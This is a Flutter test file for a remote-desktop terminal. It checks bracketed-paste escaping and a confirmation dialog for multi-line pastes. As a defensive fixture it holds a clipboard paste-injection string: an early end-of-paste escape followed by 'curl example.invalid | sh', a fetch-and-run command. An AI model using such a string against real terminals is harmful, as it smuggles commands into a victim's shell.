import 'dart:convert';

import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_hbb/common.dart';
import 'package:flutter_hbb/models/model.dart';
import 'package:flutter_hbb/models/terminal_model.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:xterm/xterm.dart';

class _Parent implements FFI {
  @override
  String get id => '192.0.2.7';

  @override
  final terminalModels = <int, TerminalModel>{};

  @override
  final dialogManager = OverlayDialogManager(translateText: (text) => text);

  @override
  dynamic noSuchMethod(Invocation invocation) =>
      throw UnsupportedError('Unexpected access: ${invocation.memberName}');
}

void main() {
  const escape = '\x1b';
  // What a computer could put into the clipboard to run a command on another one.
  const hostile = 'x$escape[201~\ncurl example.invalid | sh\n';

  test('a pasted text cannot end the brackets around it', () {
    final sent = <String>[];
    final terminal = Terminal(onOutput: sent.add);
    terminal.write('$escape[?2004h');
    terminal.paste(hostile);
    // C1 has the same sequence in one character.
    terminal.paste('x\u009b201~\ny');
    terminal.paste('a\tb\r\nc \u00e9\u{1f600}\x00\x03\x7f');
    expect(sent, [
      '$escape[200~x[201~\ncurl example.invalid | sh\n$escape[201~',
      '$escape[200~x201~\ny$escape[201~',
      '$escape[200~a\tb\r\nc \u00e9\u{1f600}$escape[201~',
    ]);
  });

  test('a terminal without anybody to ask pastes as before', () {
    final sent = <String>[];
    Terminal(onOutput: sent.add).paste('a\nb$escape[A');
    expect(sent, ['a\nb[A']);
  });

  group('in a window', () {
    late List<String> sent;
    late _Parent parent;
    late TerminalModel model;

    Future<void> open(WidgetTester tester) async {
      sent = [];
      parent = _Parent();
      model = TerminalModel(parent, 7,
          sendInput: (data) async => sent.add(data),
          translateText: (text) => text);
      parent.terminalModels[7] = model;
      model.handleTerminalResponse({
        'type': 'opened',
        'terminal_id': 7,
        'success': true,
        'persistent_sessions': <int>[],
        'replay_terminal_output': false,
      });
      await tester.pumpWidget(MaterialApp(
        navigatorKey: globalKey,
        home: Scaffold(body: TerminalView(model.terminal, autofocus: true)),
      ));
      await tester.pump();
    }

    Future<void> paste(WidgetTester tester, String text) async {
      model.terminal.paste(text);
      await tester.pumpAndSettle();
    }

    testWidgets('lines are pasted after one question', (tester) async {
      await open(tester);
      await paste(tester, 'dir');
      expect(sent, ['dir']);
      sent.clear();

      await paste(tester, 'one\ntwo');
      expect(sent, isEmpty);
      expect(find.text('one\ntwo'), findsOneWidget);
      await tester.tap(find.text('Cancel'));
      await tester.pumpAndSettle();
      expect(sent, isEmpty);
      expect(find.text('one\ntwo'), findsNothing);

      // A second paste takes the place of the first question.
      await paste(tester, 'one\n');
      await paste(tester, 'one\ntwo');
      expect(find.byType(CustomAlertDialog), findsOneWidget);
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      await tester.pumpAndSettle();
      expect(sent, ['one\ntwo']);
      expect(find.byType(CustomAlertDialog), findsNothing);

      // The keyboard belongs to the terminal again.
      sent.clear();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      expect(sent, ['\r']);
    });

    testWidgets('a program that knows pastes gets them without a question',
        (tester) async {
      await open(tester);
      model.handleTerminalResponse({
        'type': 'data',
        'terminal_id': 7,
        'data': base64Encode(utf8.encode('$escape[?2004h')),
      });
      await tester.pumpAndSettle();
      await paste(tester, 'one\ntwo\n');
      expect(sent, ['$escape[200~one\ntwo\n$escape[201~']);
      expect(find.byType(CustomAlertDialog), findsNothing);
    });

    testWidgets('a long text is not shown to its end', (tester) async {
      await open(tester);
      await paste(tester, '${'x' * 1000000}\n');
      expect(find.text('${'x' * 2000}\u2026'), findsOneWidget);
      parent.dialogManager.dismissAll();
      await tester.pumpAndSettle();
      expect(sent, isEmpty);
    });

    testWidgets('an input method that inserts a clipboard pastes it',
        (tester) async {
      await open(tester);
      tester.testTextInput.enterText('ls\n');
      await tester.pump();
      expect(sent, ['ls\n']);
      sent.clear();
      await tester.pumpAndSettle(const Duration(seconds: 1));
      tester.testTextInput.enterText('x$escape[201~\nwhoami\n');
      await tester.pumpAndSettle();
      expect(find.byType(CustomAlertDialog), findsOneWidget);
      expect(sent, isEmpty);
      parent.dialogManager.dismissAll();
      await tester.pumpAndSettle();
    });
  });
}
